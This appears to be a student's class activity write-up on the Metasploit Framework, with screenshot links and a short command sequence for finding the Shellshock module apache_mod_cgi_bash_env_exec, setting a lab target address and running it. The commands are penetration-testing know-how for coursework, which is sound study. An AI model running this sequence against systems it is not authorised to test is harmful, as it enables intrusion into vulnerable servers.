# Class Activity 11.1 - The Metasploit Framework

### Deliverable 1
![{6DA04BB3-9E54-4259-8D4A-69CB775DD087}](https://github.com/user-attachments/assets/ffcc6068-7864-48b6-96c5-58feed89a406)
![{AD867ED5-B7A5-4050-AD7D-4AC1F3E49750}](https://github.com/user-attachments/assets/aa4b445f-9e83-4933-b656-64b1764d1225)

### Deliverable 2
![{301D8CF2-6B67-4D72-9B7E-2C19274208D4}](https://github.com/user-attachments/assets/bdefc7d2-88ab-4779-9596-3c58c2350bca)
![{FB717694-0588-4805-B9C7-3C1A288A3723}](https://github.com/user-attachments/assets/87b5687a-ec6e-484e-8e8f-b7bab90b84f4)

### Deliverable 3
```
# Using the find command example to search for exploits
find /usr/share/metasploit-framework/modules/ "cgi" | grep "apache" | grep "cgi"

# How to load an exploit
use exploit</path to your exploit>
exploit(<your exploit>)
# example
use exploit/multi/http/apache_mod_cgi_bash_env_exec
exploit(multi/http/apache_mod_cgi_bash_env_exec)

# see options
options

# Next you want to set all the needed variables for your exploit. This varies exploit to exploit so make sure you understand what variables are needed.
# to set variables run set <variable name> <value>, example
set RHOSTS 10.0.5.23

# last step is to run exploit
exploit
```